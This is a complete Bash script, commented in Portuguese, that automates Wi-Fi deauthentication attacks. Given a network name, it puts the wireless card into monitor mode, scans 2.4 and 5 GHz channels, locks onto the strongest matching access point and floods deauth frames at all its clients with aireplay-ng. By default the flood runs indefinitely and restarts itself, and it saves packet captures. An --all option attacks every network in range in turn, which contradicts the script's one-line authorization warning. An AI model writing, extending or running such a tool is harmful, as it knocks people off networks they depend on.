#!/usr/bin/env bash
# wifi-deauth.sh — Deauth automático por nome da rede (SSID)
# Pede só o SSID -> entra em modo monitor -> faz scan -> escolhe o AP
# mais forte com aquele SSID -> trava o canal -> faz deauth.
# Uso: sudo ./wifi-deauth.sh "MinhaRede"
#      ./wifi-deauth.sh            (pede o SSID)

set -u
set -o pipefail
ORIGINAL_ARGS=("$@")

# ---------- defaults ----------
SSID=""
SSID_GIVEN=0
IFACE=""
CLIENT="ff:ff:ff:ff:ff:ff"   # broadcast: todos os clientes do AP
SECONDS_MODE=0               # 0 = infinito (Ctrl+C para parar)
COUNT_MODE=0                # 0 = não usado
SCAN_SECONDS=60
CAPTURE=1
DRY_RUN=0
ALL=0
DEBUG=0
MON_IFACE=""
USED_AIRMON=0
SCAN_PID=""
CAP_PID=""
DEAUTH_PID=""
WORKDIR=""
CAP_PREFIX=""
KEEP_WORKDIR=0

# ---------- cores ----------
if [[ -t 1 ]]; then
  B=$'\033[1m'; R=$'\033[31m'; G=$'\033[32m'; Y=$'\033[33m'; C=$'\033[36m'; N=$'\033[0m'
else B=""; R=""; G=""; Y=""; C=""; N=""; fi
info() { printf '%s[*]%s %s\n' "$C" "$N" "$*"; }
ok()   { printf '%s[+]%s %s\n' "$G" "$N" "$*"; }
warn() { printf '%s[!]%s %s\n' "$Y" "$N" "$*" >&2; }
err()  { printf '%s[x]%s %s\n' "$R" "$N" "$*" >&2; }
die()  { err "$*"; exit 1; }

usage() {
cat <<'EOF'
Uso: wifi-deauth.sh [SSID] [opções]

Pede só o nome da rede, entra em modo monitor, faz scan, acha o AP
com aquele SSID (o mais forte, se houver vários) e faz deauth.
Se não achar, lista as redes vistas numeradas e pede o número.

Exemplos:
  sudo ./wifi-deauth.sh "MinhaRede"
  ./wifi-deauth.sh                       # pede o SSID
  sudo ./wifi-deauth.sh "MinhaRede" --seconds 120
  sudo ./wifi-deauth.sh "MinhaRede" --count 50
  sudo ./wifi-deauth.sh "MinhaRede" --client AA:BB:CC:DD:EE:FF
  sudo ./wifi-deauth.sh "MinhaRede" --dry-run   # só scan, sem deauth

Opções:
  --iface PLACA        placa Wi-Fi (padrão: detecta wlan0 etc.)
  --client MAC         deauth só neste cliente (padrão: broadcast)
  --seconds N          para após N segundos (padrão: infinito)
  --count N            envia N deauths e para
  --scan-seconds N     tempo máximo do scan (padrão: 60)
  --no-capture         não grava .cap/.csv durante o deauth
  --dry-run            só entra em monitor, faz scan e sai
  --all                faz o deauth em TODAS as redes do scan, uma após outra
  --debug              set -x + preserva o /tmp do scan
  -h, --help           esta ajuda

Use apenas em rede sua ou com autorização. Ctrl+C restaura a placa.
EOF
}

# ---------- args ----------
while [[ $# -gt 0 ]]; do
  case "$1" in
    -h|--help) usage; exit 0 ;;
    --iface)        [[ $# -ge 2 ]] || die "--iface precisa de um valor"; IFACE="$2"; shift 2 ;;
    --iface=*)      IFACE="${1#*=}"; shift ;;
    --client)       [[ $# -ge 2 ]] || die "--client precisa de um valor"; CLIENT="$2"; shift 2 ;;
    --client=*)     CLIENT="${1#*=}"; shift ;;
    --seconds)      [[ $# -ge 2 ]] || die "--seconds precisa de um valor"; SECONDS_MODE="$2"; shift 2 ;;
    --seconds=*)    SECONDS_MODE="${1#*=}"; shift ;;
    --count)        [[ $# -ge 2 ]] || die "--count precisa de um valor"; COUNT_MODE="$2"; shift 2 ;;
    --count=*)      COUNT_MODE="${1#*=}"; shift ;;
    --scan-seconds) [[ $# -ge 2 ]] || die "--scan-seconds precisa de um valor"; SCAN_SECONDS="$2"; shift 2 ;;
    --scan-seconds=*) SCAN_SECONDS="${1#*=}"; shift ;;
    --no-capture)   CAPTURE=0; shift ;;
    --dry-run)      DRY_RUN=1; shift ;;
    --all)          ALL=1; shift ;;
    --debug)        DEBUG=1; shift ;;
    --)             shift; break ;;
    -*)             die "opção desconhecida: $1 (veja --help)" ;;
    *)              [[ -z "$SSID" ]] || die "SSID duplicado: '$1'"; SSID="$1"; SSID_GIVEN=1; shift ;;
  esac
done
while [[ $# -gt 0 ]]; do
  [[ -z "$SSID" ]] || die "SSID duplicado: '$1'"
  SSID="$1"; SSID_GIVEN=1; shift
done

# ---------- SSID (a única pergunta; no --all não é preciso) ----------
if [[ "$ALL" -eq 0 && -z "$SSID" ]]; then
  printf 'Nome da rede (SSID): '
  read -r SSID || true
fi
[[ "$ALL" -eq 1 || -n "$SSID" ]] || die "SSID vazio — informe o nome da rede."
warn "Use só em rede sua / com autorização. Ctrl+C restaura tudo."

# ---------- root (depois do SSID, pra não pedir senha antes do nome) ----------
if [[ "$(id -u)" -ne 0 ]]; then
  if command -v sudo >/dev/null 2>&1 && [[ -z "${WIFI_DEAUTH_SUDOED:-}" ]]; then
    export WIFI_DEAUTH_SUDOED=1
    if [[ "$SSID_GIVEN" -eq 0 && -n "$SSID" ]]; then
      exec sudo -- "$0" "$SSID" "${ORIGINAL_ARGS[@]}" # SSID digitado é passado de volta
    fi
    exec sudo -- "$0" "${ORIGINAL_ARGS[@]}"
  fi
  die "rode com sudo/root: sudo $0 ${SSID:+'\"$SSID\"'}"
fi

# ---------- validações ----------
command -v iw >/dev/null 2>&1        || die "falta 'iw' (sudo apt install iw)"
command -v airodump-ng >/dev/null 2>&1 || die "falta 'airodump-ng' (sudo apt install aircrack-ng)"
command -v aireplay-ng >/dev/null 2>&1 || die "falta 'aireplay-ng' (sudo apt install aircrack-ng)"
[[ "$SCAN_SECONDS" =~ ^[0-9]+$ && "$SCAN_SECONDS" -ge 5 ]] || die "--scan-seconds deve ser >= 5"
[[ "$SECONDS_MODE" =~ ^[0-9]+$ ]] || die "--seconds deve ser número"
[[ "$COUNT_MODE"    =~ ^[0-9]+$ ]] || die "--count deve ser número"
[[ "$COUNT_MODE" -eq 0 || "$SECONDS_MODE" -eq 0 ]] || die "use --seconds OU --count, não os dois"
[[ "$CLIENT" =~ ^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$ ]] || die "--client inválido: $CLIENT"
if [[ "$ALL" -eq 1 && "$SECONDS_MODE" -eq 0 && "$COUNT_MODE" -eq 0 ]]; then
  SECONDS_MODE=30   # --all sem tempo: 30s por rede, senão a primeira travaria tudo
  info "--all sem --seconds/--count: usando 30s por rede."
fi
[[ "$DEBUG" -eq 1 ]] && { set -x; KEEP_WORKDIR=1; }

# ---------- limpeza / restauração ----------
cleanup() {
  local rc=$?
  trap - INT TERM EXIT
  [[ -n "$SCAN_PID" ]] && kill "$SCAN_PID" 2>/dev/null || true
  [[ -n "$CAP_PID"  ]] && kill "$CAP_PID"  2>/dev/null || true
  [[ -n "$DEAUTH_PID" ]] && kill "$DEAUTH_PID" 2>/dev/null || true
  wait 2>/dev/null || true
  if [[ -n "$MON_IFACE" ]]; then
    if [[ "$USED_AIRMON" -eq 1 ]] && command -v airmon-ng >/dev/null 2>&1; then
      airmon-ng stop "$MON_IFACE" >/dev/null 2>&1 || true
    elif [[ -n "$IFACE" ]]; then
      iw dev "$IFACE" set type managed >/dev/null 2>&1 || true
      ip link set "$IFACE" up >/dev/null 2>&1 || true
    fi
    # tenta religar o gerenciador de rede
    systemctl restart NetworkManager >/dev/null 2>&1 || \
      systemctl restart wpa_supplicant >/dev/null 2>&1 || true
  fi
  if [[ -n "$WORKDIR" && -d "$WORKDIR" && "$KEEP_WORKDIR" -eq 0 ]]; then rm -rf "$WORKDIR"; fi
  [[ -n "$CAP_PREFIX" ]] && info "Captura salva em: ${CAP_PREFIX}*.cap / *.csv"
  exit "$rc"
}
trap cleanup INT TERM EXIT

# ---------- detecção da placa ----------
detect_iface() {
  if [[ -n "$IFACE" ]]; then
    iw dev "$IFACE" info >/dev/null 2>&1 || die "placa '$IFACE' não encontrada (iw dev)"
    printf '%s\n' "$IFACE"; return
  fi
  # primeira interface managed (ignora P2P-device, lo, eth...)
  local iface
  iface=$(iw dev 2>/dev/null | awk '
    /Interface / { iface=$2 }
    /type managed/ && iface != "" { print iface; exit }
  ')
  [[ -n "$iface" ]] && { printf '%s\n' "$iface"; return; }
  iface=$(ip -o link show 2>/dev/null | awk -F': ' '$2 ~ /^wlan[0-9]/ {print $2; exit}')
  [[ -n "$iface" ]] || die "nenhuma placa Wi-Fi (wlan*) encontrada. Verifique com: iw dev"
  printf '%s\n' "$iface"
}
IFACE="$(detect_iface)"
info "Placa detectada: $IFACE"

# ---------- busca rápida em modo gerenciado (iw scan) ----------
# Antes de ir pro monitor: o scan ativo em gerenciado acha o AP de forma
# bem mais confiável que o hopping do airodump em placas Intel. Se achar
# BSSID+canal, o monitor só entra pra deauth (e travar o canal). Se não
# achar, cai pro airodump + lista numerada de sempre.
scan_managed_target() {
  command -v timeout >/dev/null 2>&1 || return 1
  local out
  out="$(timeout 25 iw dev "$IFACE" scan 2>/dev/null)" || return 1
  [[ -n "$out" ]] || return 1
  if command -v python3 >/dev/null 2>&1; then
    # python3 -c (não heredoc): o heredoc roubaria o stdin do pipe do iw scan
    printf '%s\n' "$out" | python3 -c '
import sys
want = sys.argv[1].strip().lower()
def channel(freq):
    if 2407 <= freq <= 2484: return (freq - 2407) // 5
    if 5000 <= freq <= 5900: return (freq - 5000) // 5
    return 0
best = None; cur = {}
def consider():
    global best
    # Match exato vence; senão vale prefixo (ex.: "Rede" -> "Rede2G",
    # que é como a rede aparece de fato — não existe SSID só "Rede").
    ssid = cur.get("ssid") or ""
    if not ssid or not cur.get("bssid"): return
    low = ssid.lower()
    if low == want: key = 1
    elif low.startswith(want): key = 0
    else: return
    cand = (key, cur["bssid"], cur.get("ch", 0), cur.get("pw", -999))
    # (1, pw) exato > (0, pw) prefixo; dentro de cada grupo, o mais forte.
    if best is None or (cand[0], cand[3]) > (best[0], best[3]): best = cand
for line in sys.stdin:
    s = line.lstrip()  # iw indentá com tab: freq/signal/SSID não vêm na coluna 0
    if s.startswith("BSSID:"):
        consider()
        cur = {"bssid": s.split(":", 1)[1].split()[0]}  # "MAC (on wlan0)" -> só o MAC
    elif s.startswith("freq:"):
        try: cur["ch"] = channel(int(s.split(":", 1)[1].strip()))
        except ValueError: pass
    elif s.startswith("signal:"):
        try: cur["pw"] = int(float(s.split(":", 1)[1].split()[0]))  # "-24.00"
        except Exception: pass
    elif s.startswith("SSID:"):
        cur["ssid"] = s.split(":", 1)[1].strip()
consider()
if best and best[2]: print(f"{best[1]} {best[2]} {best[3]}")
sys.exit(0 if best and best[2] else 1)
' "$SSID"
  else
    printf '%s\n' "$out" | awk -v want="$(printf '%s' "$SSID" | tr '[:upper:]' '[:lower:]')" '
      BEGIN { epw=-999; ppw=-999 }
      function consider(   low) {
        if (ssid == "" || bssid == "" || ch <= 0) return
        low = tolower(ssid)
        if (low == want && pw > epw) { epw=pw; eb=bssid; ec=ch }
        else if (index(low, want) == 1 && pw > ppw) { ppw=pw; pb=bssid; pc=ch }
      }
      /^BSSID:/ { consider(); bssid=$2; ssid=""; ch=0; pw=-999 }
      /^[[:space:]]*freq:/ { f=$2+0; if (f>=2407 && f<=2484) ch=int((f-2407)/5); else if (f>=5000 && f<=5900) ch=int((f-5000)/5) }
      /^[[:space:]]*signal:/ { pw=$2+0 }
      /^[[:space:]]*SSID:/ { ssid=$2 }
      END { consider(); if (eb != "") print eb, ec, epw; else if (pb != "") print pb, pc, ppw }'
  fi
}

MGMT_TARGET=""
# No --all não adianta gastar 25s no iw scan de um SSID que pode nem vir.
if [[ "$ALL" -eq 0 && -n "$SSID" ]] && ! iw dev "$IFACE" info 2>/dev/null | grep -q 'type monitor'; then
  info "procurando \"$SSID\" em modo gerenciado (iw scan, até 25s)..."
  if MGMT_TARGET="$(scan_managed_target)"; then
    ok "achado em gerenciado: $MGMT_TARGET"
  else
    info "não achou em gerenciado — vai pro monitor + airodump."
  fi
fi

# já está em monitor?
monitor_iface() {
  iw dev 2>/dev/null | awk '
    /Interface / { iface=$2 }
    /type monitor/ && iface != "" { print iface; exit }
  '
}
MON_IFACE="$(monitor_iface || true)"
if [[ -n "$MON_IFACE" ]]; then
  ok "já está em modo monitor: $MON_IFACE"
else
  info "ligando modo monitor em $IFACE..."
  # airmon-ng: mata NetworkManager/wpa_supplicant e cria <iface>mon
  if command -v airmon-ng >/dev/null 2>&1; then
    airmon-ng check kill >/dev/null 2>&1 || true
    airmon-ng start "$IFACE" >/dev/null 2>&1 || true
    MON_IFACE="$(monitor_iface || true)"
    [[ -n "$MON_IFACE" ]] && USED_AIRMON=1
  fi
  # fallback sem airmon-ng: iw direto
  if [[ -z "$MON_IFACE" ]]; then
    ip link set "$IFACE" down >/dev/null 2>&1 || true
    iw dev "$IFACE" set type monitor >/dev/null 2>&1 \
      || die "não consegui colocar $IFACE em monitor (driver sem suporte?)"
    ip link set "$IFACE" up >/dev/null 2>&1 || true
    MON_IFACE="$IFACE"
  fi
fi
ok "modo monitor ativo: $MON_IFACE"

# Canais que o airodump vai pular: 2.4 GHz E 5 GHz.
# Sem isso ele só pula 2.4 GHz e rede 5 GHz (ex.: Rede5G, canal 36+)
# nunca aparece no scan de monitor. Lista vem do `iw list` da própria placa
# (ignorando canais disabled); fallback fixo se não conseguir ler.
CHANNELS="$(iw list 2>/dev/null | grep -E 'MHz \[' | grep -v disabled \
  | awk '{print $4}' | tr -d '[]' | sort -un | paste -sd, -)"
[[ -n "$CHANNELS" ]] || CHANNELS="1,2,3,4,5,6,7,8,9,10,11,12,13,36,40,44,48,52,56,60,64,100,104,108,112,116,120,124,128,132,136,140,144,149,153,157,161,165"
info "canais de scan (2.4 + 5 GHz): $CHANNELS"

# ---------- parse do CSV do airodump ----------
# Imprime: BSSID CHANNEL POWER  (AP mais forte com o SSID, case-insensitive)
# Devolve 1 se ainda não apareceu.
find_target() {
  local csv="$1"
  [[ -f "$csv" ]] || return 1
  # list_networks ja vem do mais forte pro mais fraco: primeira casada e a melhor.
  local want
  want="$(printf '%s' "$SSID" | tr '[:upper:]' '[:lower:]')"
  # Bug corrigido: o awk saia com 0 mesmo sem match, o `if out=...` quebrava
  # o polling no 1o CSV (antes do AP aparecer) e caia na lista numerada.
  local out
  # Exato primeiro; sem exato, o 1º prefixo da lista (já vem do mais forte
  # pro mais fraco) — "Rede" casa com "Rede2G".
  out=$(list_networks "$csv" | awk -F'\t' -v want="$want" '
    tolower($2) == want { print $3, $4, $5; found=1; exit }
    index(tolower($2), want) == 1 && pref == "" { pref=$3" "$4" "$5 }
    END { if (!found && pref != "") print pref }')
  [[ -n "$out" ]] || return 1
  printf '%s\n' "$out"
}

# Lista redes vistas:  N <TAB> SSID <TAB> BSSID <TAB> canal <TAB> sinal
# Uma linha por BSSID, do sinal mais forte para o mais fraco.
list_networks() {
  local csv="$1"
  [[ -f "$csv" ]] || return 1
  if command -v python3 >/dev/null 2>&1; then
    # Guiado pelo cabecalho REAL do arquivo: a posicao de channel/Power/ESSID
    # muda entre versoes do airodump-ng, entao nao da pra fixar coluna.
    # Linha em branco inicial e secao "# STATION" (colunas diferentes) sao ignoradas.
    python3 - "$csv" <<'PY'
import csv, sys
seen = {}
try:
    with open(sys.argv[1], newline='', errors='replace') as f:
        lines = [l for l in f if l.strip() and not l.startswith('#')]
    if not lines:
        sys.exit(0)
    reader = csv.reader(lines)
    header = next(reader)
    idx = {name.strip(): i for i, name in enumerate(header)}
    def get(r, name):
        i = idx.get(name)
        return r[i].strip() if i is not None and i < len(r) else ''
    for r in reader:
        if len(r) < 2:
            continue
        essid, bssid = get(r, 'ESSID'), get(r, 'BSSID')
        if not essid or not bssid or bssid in seen:
            continue
        try:
            ch = int(get(r, 'channel') or 0)
            pw = int(get(r, 'Power') or get(r, 'Signal') or -999)
        except ValueError:
            continue
        seen[bssid] = (essid, ch, pw)
except Exception:
    pass
for i, (bssid, (essid, ch, pw)) in enumerate(
        sorted(seen.items(), key=lambda kv: kv[1][2], reverse=True), 1):
    print(f"{i}\t{essid}\t{bssid}\t{ch}\t{pw}")
PY
  else
    # fallback awk: acha canal/Power no cabecalho, ESSID e o penultimo campo
    awk -F, '
      $1 == "BSSID" { for (i=1;i<=NF;i++) { if ($i=="channel") ci=i; if ($i=="Power"||$i=="Signal") pi=i } next }
      $1 ~ /^[0-9A-Fa-f]{2}:/ && ci && pi {
        essid=$(NF-1); gsub(/^[ \t]+|[ \t]+$/, "", essid)
        if (essid != "") print $(pi)+0, $1, $(ci)+0, essid
      }' "$csv" | sort -nr | awk '{ printf "%d\t%s\t%s\t%d\t%d\n", NR, $4, $2, $3, $1 }'
  fi
}

# Carrega list_networks() em NET_SSID/NET_BSSID/NET_CH/NET_PW.
# Devolve o total (0 se nenhuma rede).
load_networks() {
  NET_SSID=(); NET_BSSID=(); NET_CH=(); NET_PW=()
  local n ssid bssid ch pw
  while IFS=$'\t' read -r n ssid bssid ch pw; do
    [[ -n "$ssid" && -n "$bssid" ]] || continue
    NET_SSID+=("$ssid"); NET_BSSID+=("$bssid"); NET_CH+=("$ch"); NET_PW+=("$pw")
  done < <(list_networks "$1")
  printf '%s\n' "${#NET_SSID[@]}"
}

# Mostra a lista numerada e pede o número até o usuário acertar.
# Define TARGET="BSSID canal sinal" e SSID da rede escolhida.
pick_network_by_number() {
  local count="${#NET_SSID[@]}"
  [[ "$count" -gt 0 ]] || return 1
  local i
  info "redes encontradas no scan:"
  for (( i=0; i<count; i++ )); do
    printf '  %s) %s  [%s] canal %s  %s dBm\n' \
      "$((i+1))" "${NET_SSID[$i]}" "${NET_BSSID[$i]}" "${NET_CH[$i]}" "${NET_PW[$i]}"
  done
  local escolha
  while :; do
    printf 'Escolha o número da rede (1-%s): ' "$count"
    if ! read -r escolha; then
      err "sem entrada — cancelado."
      return 1
    fi
    if [[ "$escolha" =~ ^[0-9]+$ ]] && (( 10#$escolha >= 1 && 10#$escolha <= count )); then
      local idx=$((10#$escolha - 1))
      SSID="${NET_SSID[$idx]}"
      TARGET="${NET_BSSID[$idx]} ${NET_CH[$idx]} ${NET_PW[$idx]}"
      ok "rede escolhida: \"$SSID\""
      return 0
    fi
    warn "\"$escolha\" inválido — digite um número de 1 a $count."
  done
}

# Scan em modo monitor por $SSID (usa $WORKDIR/$SCAN_PREFIX).
# Encontra -> TARGET="BSSID canal sinal". Não encontra -> lista numerada
# das redes do último CSV e define TARGET/SSID pela escolha.
scan_in_monitor() {
  info "scaneando por \"$SSID\" (até ${SCAN_SECONDS}s)..."
  airodump-ng --output-format csv -w "$SCAN_PREFIX" --channel "$CHANNELS" "$MON_IFACE" \
    >"$WORKDIR/scan.log" 2>&1 &
  SCAN_PID=$!
  local deadline=$((SECONDS + SCAN_SECONDS)) out f
  while [[ $SECONDS -lt $deadline ]]; do
    sleep 2
    kill -0 "$SCAN_PID" 2>/dev/null || break
    for f in "$SCAN_PREFIX"-*.csv; do
      [[ -f "$f" ]] || continue
      if out="$(find_target "$f")"; then
        SCAN_CSV="$f"; TARGET="$out"
        break 2
      fi
    done
  done
  kill "$SCAN_PID" 2>/dev/null || true; SCAN_PID=""
  wait 2>/dev/null || true

  [[ -n "$TARGET" ]] && return 0
  err "rede \"$SSID\" não encontrada em ${SCAN_SECONDS}s — mostrando o que o scan achou."
  SCAN_CSV=""
  for f in "$SCAN_PREFIX"-*.csv; do [[ -f "$f" ]] && SCAN_CSV="$f"; done
  [[ -n "$SCAN_CSV" ]] || die "scan não gerou CSV nenhum (placa sem suporte a monitor?)."
  load_networks "$SCAN_CSV" >/dev/null   # sem $(): as listas precisam ficar no shell atual
  if [[ ${#NET_SSID[@]} -eq 0 ]]; then
    KEEP_WORKDIR=1
    warn "scan.log / CSV preservados em: $WORKDIR"
    [[ -f "$WORKDIR/scan.log" ]] && { info "últimas linhas do scan.log:"; tail -n 15 "$WORKDIR/scan.log" | sed 's/^/  /'; }
    [[ -f "$SCAN_CSV" ]] && { info "cabeçalho do CSV (1ª linha útil):"; grep -m1 -v '^[[:space:]]*$' "$SCAN_CSV" | sed 's/^/  /'; info "linhas no CSV: $(wc -l < "$SCAN_CSV")"; }
    ls -lh "$SCAN_PREFIX"-*.csv 2>/dev/null | sed 's/^/  /' || true
    die "nenhuma rede vista. Dica: aproxime-se e tente de novo (2.4/5 GHz)."
  fi
  pick_network_by_number || die "nenhuma rede selecionada."
}

# Scan em modo monitor sem alvo fixo: carrega TODAS as redes em NET_*.
scan_all_networks() {
  info "scaneando TODAS as redes (até ${SCAN_SECONDS}s)..."
  airodump-ng --output-format csv -w "$SCAN_PREFIX" --channel "$CHANNELS" "$MON_IFACE" \
    >"$WORKDIR/scan.log" 2>&1 &
  SCAN_PID=$!
  local deadline=$((SECONDS + SCAN_SECONDS)) f
  while [[ $SECONDS -lt $deadline ]]; do
    sleep 2
    kill -0 "$SCAN_PID" 2>/dev/null || break
  done
  kill "$SCAN_PID" 2>/dev/null || true; SCAN_PID=""
  wait 2>/dev/null || true
  SCAN_CSV=""
  for f in "$SCAN_PREFIX"-*.csv; do [[ -f "$f" ]] && SCAN_CSV="$f"; done
  [[ -n "$SCAN_CSV" ]] || die "scan não gerou CSV nenhum (placa sem suporte a monitor?)."
  load_networks "$SCAN_CSV" >/dev/null
  [[ ${#NET_SSID[@]} -gt 0 ]] || die "nenhuma rede vista no scan."
  info "redes encontradas: ${#NET_SSID[@]}"
  local i
  for (( i=0; i<${#NET_SSID[@]}; i++ )); do
    printf '  %d) %s  [%s] canal %s  %s dBm\n' \
      "$((i+1))" "${NET_SSID[$i]}" "${NET_BSSID[$i]}" "${NET_CH[$i]}" "${NET_PW[$i]}"
  done
}

# Deauth de UMA rede: trava o canal, (opcional) captura e roda o aireplay-ng
# segundo --count / --seconds / padrão infinito (Ctrl+C). Usa $SSID, $TARGET.
deauth_one() {
  local BSSID CHANNEL POWER
  read -r BSSID CHANNEL POWER <<<"$TARGET"
  [[ -n "$BSSID" && -n "$CHANNEL" ]] || die "alvo inválido: '$TARGET'"
  ok "alvo: \"$SSID\""
  info "BSSID: $BSSID   canal: $CHANNEL   sinal: $POWER dBm"
  # Trava o canal e CONFERE: no iwlwifi o iw pode dar exit 0 sem sintonizar
  # de fato, e aí o aireplay fica em "channel -1" esperando beacon que não
  # vem (foi o caso de uma rede de 5 GHz no canal 153). Tenta até 3x, com espera.
  local try cur_ch=""
  for try in 1 2 3; do
    iw dev "$MON_IFACE" set channel "$CHANNEL" >/dev/null 2>&1 || true
    sleep 1
    cur_ch="$(iw dev "$MON_IFACE" info 2>/dev/null | awk '/^[[:space:]]*channel /{print $2; exit}')"
    [[ "$cur_ch" == "$CHANNEL" ]] && break
  done
  if [[ "$cur_ch" == "$CHANNEL" ]]; then
    info "canal travado: $CHANNEL$([[ "$CHANNEL" -ge 32 ]] && echo ' (5 GHz)')"
  else
    warn "canal $CHANNEL não confirmou (iw dev diz: ${cur_ch:-sem canal}) — seguindo mesmo assim; se o beacon não vier, verifique o SSID e o canal."
  fi

  local SCRIPT_DIR CAP_DIR safe_ssid CAP_PREFIX=""
  SCRIPT_DIR="$(cd -- "$(dirname -- "$0")" 2>/dev/null && pwd || pwd)"
  CAP_DIR="${CAPTURE_DIR:-$SCRIPT_DIR/captures}"
  if [[ "$CAPTURE" -eq 1 ]]; then
    mkdir -p "$CAP_DIR" 2>/dev/null || CAP_DIR="$WORKDIR"
    safe_ssid="$(printf '%s' "$SSID" | tr -cd 'A-Za-z0-9._-')"
    [[ -n "$safe_ssid" ]] || safe_ssid="rede"
    CAP_PREFIX="$CAP_DIR/deauth-${safe_ssid}-$(date +%Y%m%d-%H%M%S)"
    info "capturando em $CAP_PREFIX.*"
    airodump-ng --output-format cap,csv -w "$CAP_PREFIX" \
      --bssid "$BSSID" -c "$CHANNEL" "$MON_IFACE" \
      >"$WORKDIR/cap.log" 2>&1 &
    CAP_PID=$!
  fi

  # -h no aireplay-ng é o MAC de origem (não a placa!): usa -s com o BSSID
  # do AP e passa a placa como último argumento. Antes era -h "$MON_IFACE"
  # e dava "Invalid source MAC address" saindo na hora.
  info "deauth iniciado (destino: $CLIENT, origem: $BSSID) — Ctrl+C para parar"
  if [[ "$COUNT_MODE" -gt 0 ]]; then
    info "enviando $COUNT_MODE deauth(s)..."
    aireplay-ng --deauth "$COUNT_MODE" --ignore-negative-one -a "$BSSID" -c "$CLIENT" -s "$BSSID" "$MON_IFACE"
  elif [[ "$SECONDS_MODE" -gt 0 ]]; then
    aireplay-ng --deauth 0 --ignore-negative-one -a "$BSSID" -c "$CLIENT" -s "$BSSID" "$MON_IFACE" \
      >"$WORKDIR/deauth.log" 2>&1 &
    DEAUTH_PID=$!
    info "ficando por ${SECONDS_MODE}s..."
    sleep "$SECONDS_MODE"
    kill "$DEAUTH_PID" 2>/dev/null || true
    wait "$DEAUTH_PID" 2>/dev/null || true
    DEAUTH_PID=""
  else
    # padrão: fica deauth até Ctrl+C. Se o aireplay sair sozinho, reinicia
    # em vez de encerrar o script (antes saia em 1s por causa do -h).
    while :; do
      aireplay-ng --deauth 0 --ignore-negative-one -a "$BSSID" -c "$CLIENT" -s "$BSSID" "$MON_IFACE" || true
      warn "aireplay saiu — reiniciando o deauth (Ctrl+C para parar de vez)..."
      sleep 2
    done
  fi
  # Para a captura DEPOIS do deauth, senão o .cap ficava vazio (flush no kill).
  [[ -n "$CAP_PID" ]] && { kill "$CAP_PID" 2>/dev/null || true; wait "$CAP_PID" 2>/dev/null || true; CAP_PID=""; }
  if [[ -n "$CAP_PREFIX" ]]; then
    if compgen -G "${CAP_PREFIX}.*" >/dev/null; then ok "captura salva em $CAP_PREFIX.*"; fi
  fi
  ok "deauth finalizado: \"$SSID\""
}

# ---------- scan ----------
WORKDIR="$(mktemp -d /tmp/wifi-deauth.XXXXXX)" || die "mktemp falhou"
chmod 755 "$WORKDIR" 2>/dev/null || true   # pra inspecionar sem sudo se der erro
SCAN_PREFIX="$WORKDIR/scan"
TARGET="${MGMT_TARGET:-}"; SCAN_CSV=""
if [[ "$ALL" -eq 1 ]]; then
  # --all: um scan só, depois deauth em cada rede, uma após outra.
  [[ -n "$TARGET" ]] && info "ignorando o scan gerenciado no --all (precisa de todas as redes)."
  scan_all_networks
  [[ "$DRY_RUN" -eq 1 ]] && { ok "dry-run: ${#NET_SSID[@]} redes vistas, sem deauth."; exit 0; }
  local_all=("${NET_SSID[@]}"); local_bssid=("${NET_BSSID[@]}")
  local_ch=("${NET_CH[@]}"); local_pw=("${NET_PW[@]}")
  for (( i=0; i<${#local_all[@]}; i++ )); do
    SSID="${local_all[$i]}"
    TARGET="${local_bssid[$i]} ${local_ch[$i]} ${local_pw[$i]}"
    info "=== rede $((i+1))/${#local_all[@]}: \"$SSID\" ==="
    deauth_one
  done
  ok "deauth finalizado em todas as redes."
  exit 0
fi

if [[ -n "$TARGET" ]]; then
  info "usando BSSID/canal do scan gerenciado, sem precisar do airodump."
else
  scan_in_monitor
fi
[[ "$DRY_RUN" -eq 1 ]] && { ok "dry-run: scan OK, sem deauth."; exit 0; }

# ---------- deauth (uma rede, depois pergunta a próxima) ----------
deauth_one
# No modo infinito o deauth só volta com Ctrl+C (que sai no trap), então
# o "próxima rede" só faz sentido com --seconds/--count.
if [[ "$COUNT_MODE" -gt 0 || "$SECONDS_MODE" -gt 0 ]]; then
  while :; do
    printf 'Outra rede? Digite o SSID (ou Enter para sair): '
    if ! read -r next_ssid; then echo; break; fi
    [[ -z "$next_ssid" || "$next_ssid" == "sair" || "$next_ssid" == "Sair" || "$next_ssid" == "SAIR" ]] && break
    SSID="$next_ssid"
    TARGET=""
    scan_in_monitor || break
    deauth_one
  done
fi
ok "tudo feito."
exit 0
